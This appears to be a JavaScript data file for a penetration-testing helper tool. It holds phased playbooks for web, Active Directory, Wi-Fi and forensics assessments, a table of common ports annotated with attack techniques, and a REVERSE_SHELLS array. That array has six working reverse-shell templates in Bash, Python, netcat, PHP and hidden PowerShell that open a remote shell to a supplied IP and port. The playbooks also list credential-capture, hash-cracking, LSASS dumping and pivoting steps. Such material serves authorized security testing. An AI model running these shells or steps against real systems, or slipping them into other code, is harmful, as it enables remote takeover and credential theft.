export const PENTEST_PLAYBOOKS = [
  {
    id: 'web-pentest',
    title: 'External Web Application Pentest',
    scope: 'Authorized Web / API Assessment',
    duration: '5 Phases',
    phases: [
      {
        name: '01. Passive Recon & Asset Discovery',
        steps: [
          { id: 'w1', text: 'Enumerate subdomains passively with Subfinder & Amass', toolId: 'subfinder' },
          { id: 'w2', text: 'Harvest employee emails & metadata via theHarvester', toolId: 'theharvester' },
          { id: 'w3', text: 'Fingerprint web stack, CMS, and headers with WhatWeb', toolId: 'whatweb' },
        ],
      },
      {
        name: '02. Port & Service Mapping',
        steps: [
          { id: 'w4', text: 'Run full TCP port & service version scan with Nmap (-sV -sC)', toolId: 'nmap' },
          { id: 'w5', text: 'Audit server misconfigurations & dangerous files via Nikto', toolId: 'nikto' },
        ],
      },
      {
        name: '03. Content & Parameter Discovery',
        steps: [
          { id: 'w6', text: 'Brute-force hidden directories and backup files with Gobuster', toolId: 'gobuster' },
          { id: 'w7', text: 'Fuzz hidden GET/POST parameters with ffuf (-ac)', toolId: 'ffuf' },
          { id: 'w8', text: 'Run YAML CVE templates against discovered endpoints via Nuclei', toolId: 'nuclei' },
        ],
      },
      {
        name: '04. Vulnerability Exploitation',
        steps: [
          { id: 'w9', text: 'Intercept & tamper auth/session flows in Burp Suite Repeater', toolId: 'burpsuite' },
          { id: 'w10', text: 'Test injectable parameters for SQLi with SQLMap (-r req.txt)', toolId: 'sqlmap' },
          { id: 'w11', text: 'Verify OS command injection vectors using Commix', toolId: 'commix' },
        ],
      },
      {
        name: '05. Evidence & Reporting',
        steps: [
          { id: 'w12', text: 'Sanitize screenshots/PDFs and organize findings in CherryTree', toolId: 'cherrytree' },
          { id: 'w13', text: 'Aggregate scanner XMLs and export executive report in Dradis', toolId: 'dradis' },
        ],
      },
    ],
  },
  {
    id: 'ad-internal',
    title: 'Internal Active Directory Audit',
    scope: 'Corporate LAN / Domain Assessment',
    duration: '4 Phases',
    phases: [
      {
        name: '01. Network Discovery & Poisoning',
        steps: [
          { id: 'ad1', text: 'Sweep live hosts & SMB/LDAP/Kerberos ports with Masscan/Nmap', toolId: 'nmap' },
          { id: 'ad2', text: 'Listen for LLMNR/NBT-NS broadcasts & capture Net-NTLMv2 via Responder', toolId: 'responder' },
          { id: 'ad3', text: 'Crack captured Net-NTLMv2 hashes offline using Hashcat (-m 5600)', toolId: 'hashcat' },
        ],
      },
      {
        name: '02. AD Graph & Enumeration',
        steps: [
          { id: 'ad4', text: 'Collect AD users, groups, ACLs, and sessions for BloodHound', toolId: 'bloodhound' },
          { id: 'ad5', text: 'Enumerate accessible SMB shares & signing status with NetExec', toolId: 'crackmapexec' },
        ],
      },
      {
        name: '03. Kerberos & Credential Attacks',
        steps: [
          { id: 'ad6', text: 'Perform Kerberoasting via Impacket GetUserSPNs.py', toolId: 'impacket' },
          { id: 'ad7', text: 'Dump LSASS/SAM/NTDS credentials on compromised hosts', toolId: 'mimikatz' },
        ],
      },
      {
        name: '04. Lateral Movement & Pivoting',
        steps: [
          { id: 'ad8', text: 'Establish SOCKS5 pivot into restricted VLANs with Chisel', toolId: 'chisel' },
          { id: 'ad9', text: 'Audit local Linux/Windows privesc paths with LinPEAS/WinPEAS', toolId: 'linpeas' },
        ],
      },
    ],
  },
  {
    id: 'wifi-audit',
    title: '802.11 Wireless Security Audit',
    scope: 'Authorized Wi-Fi Assessment',
    duration: '3 Phases',
    phases: [
      {
        name: '01. Passive RF & AP Reconnaissance',
        steps: [
          { id: 'wf1', text: 'Enable monitor mode & survey BSSIDs/clients with Aircrack-ng', toolId: 'aircrack-ng' },
          { id: 'wf2', text: 'Detect hidden SSIDs and rogue APs passively with Kismet', toolId: 'kismet' },
        ],
      },
      {
        name: '02. Handshake / PMKID Capture',
        steps: [
          { id: 'wf3', text: 'Automate PMKID & 4-way handshake capture with Wifite2', toolId: 'wifite' },
        ],
      },
      {
        name: '03. Offline Key Strength Testing',
        steps: [
          { id: 'wf4', text: 'Convert cap to hc22000 and audit passphrase strength in Hashcat', toolId: 'hashcat' },
        ],
      },
    ],
  },
  {
    id: 'forensics-triage',
    title: 'Incident Response & Forensics Triage',
    scope: 'DFIR / Memory & Firmware',
    duration: '3 Phases',
    phases: [
      {
        name: '01. Memory & Process Forensics',
        steps: [
          { id: 'df1', text: 'Analyze process trees, network sockets & malfind in Volatility 3', toolId: 'volatility3' },
          { id: 'df2', text: 'Inspect PCAP network captures for C2 beacons with TShark/Wireshark', toolId: 'tshark' },
        ],
      },
      {
        name: '02. Binary & Firmware Extraction',
        steps: [
          { id: 'df3', text: 'Extract embedded filesystems from firmware images with Binwalk', toolId: 'binwalk' },
          { id: 'df4', text: 'Decompile suspicious executables in Ghidra for IOCs', toolId: 'ghidra' },
        ],
      },
      {
        name: '03. Artifact & Disk Timeline',
        steps: [
          { id: 'df5', text: 'Check document/image EXIF metadata for origin clues', toolId: 'exiftool' },
          { id: 'df6', text: 'Build disk forensic timeline and recover deleted files in Autopsy', toolId: 'autopsy' },
        ],
      },
    ],
  },
];

export const COMMON_PORTS = [
  { port: '21', proto: 'TCP', service: 'FTP', notes: 'Check anonymous login; cleartext creds' },
  { port: '22', proto: 'TCP', service: 'SSH', notes: 'Key-based auth, Hydra brute-force, version CVEs' },
  { port: '23', proto: 'TCP', service: 'Telnet', notes: 'Cleartext remote shell; sniffable with Wireshark' },
  { port: '25', proto: 'TCP', service: 'SMTP', notes: 'User enum (VRFY/EXPN), open relay checks' },
  { port: '53', proto: 'TCP/UDP', service: 'DNS', notes: 'Zone transfer (AXFR), subdomain enum' },
  { port: '80 / 443', proto: 'TCP', service: 'HTTP/HTTPS', notes: 'Gobuster, Nikto, Burp Suite, SQLMap, Nuclei' },
  { port: '88', proto: 'TCP/UDP', service: 'Kerberos', notes: 'AS-REP Roasting, Kerberoasting (Impacket)' },
  { port: '139 / 445', proto: 'TCP', service: 'SMB', notes: 'NetExec shares, EternalBlue, Responder relay' },
  { port: '161', proto: 'UDP', service: 'SNMP', notes: 'Community strings (public/private), MIB dump' },
  { port: '389 / 636', proto: 'TCP', service: 'LDAP/S', notes: 'BloodHound AD enumeration, anonymous bind' },
  { port: '1433', proto: 'TCP', service: 'MSSQL', notes: 'xp_cmdshell, Impacket mssqlclient' },
  { port: '3306', proto: 'TCP', service: 'MySQL', notes: 'Hydra, SQLMap, UDF privilege escalation' },
  { port: '3389', proto: 'TCP', service: 'RDP', notes: 'BlueKeep, credential spray, xfreerdp' },
  { port: '5985 / 5986', proto: 'TCP', service: 'WinRM', notes: 'Evil-WinRM shell with valid creds/hash' },
  { port: '6379', proto: 'TCP', service: 'Redis', notes: 'Unauthenticated RCE / SSH key write' },
  { port: '27017', proto: 'TCP', service: 'MongoDB', notes: 'Unauthenticated DB dump, NoSQLMap' },
];

export const REVERSE_SHELLS = [
  {
    id: 'bash-tcp',
    name: 'Bash TCP',
    template: (ip, port) => `bash -i >& /dev/tcp/${ip}/${port} 0>&1`,
  },
  {
    id: 'bash-196',
    name: 'Bash 196',
    template: (ip, port) => `0<&196;exec 196<>/dev/tcp/${ip}/${port}; sh <&196 >&196 2>&196`,
  },
  {
    id: 'python3',
    name: 'Python3 Socket',
    template: (ip, port) =>
      `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'`,
  },
  {
    id: 'nc-mkfifo',
    name: 'Netcat mkfifo (OpenBSD)',
    template: (ip, port) => `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc ${ip} ${port} >/tmp/f`,
  },
  {
    id: 'php-exec',
    name: 'PHP Exec',
    template: (ip, port) =>
      `php -r '$sock=fsockopen("${ip}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`,
  },
  {
    id: 'powershell',
    name: 'PowerShell TCP',
    template: (ip, port) =>
      `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$client = New-Object System.Net.Sockets.TCPClient('${ip}',${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`,
  },
];
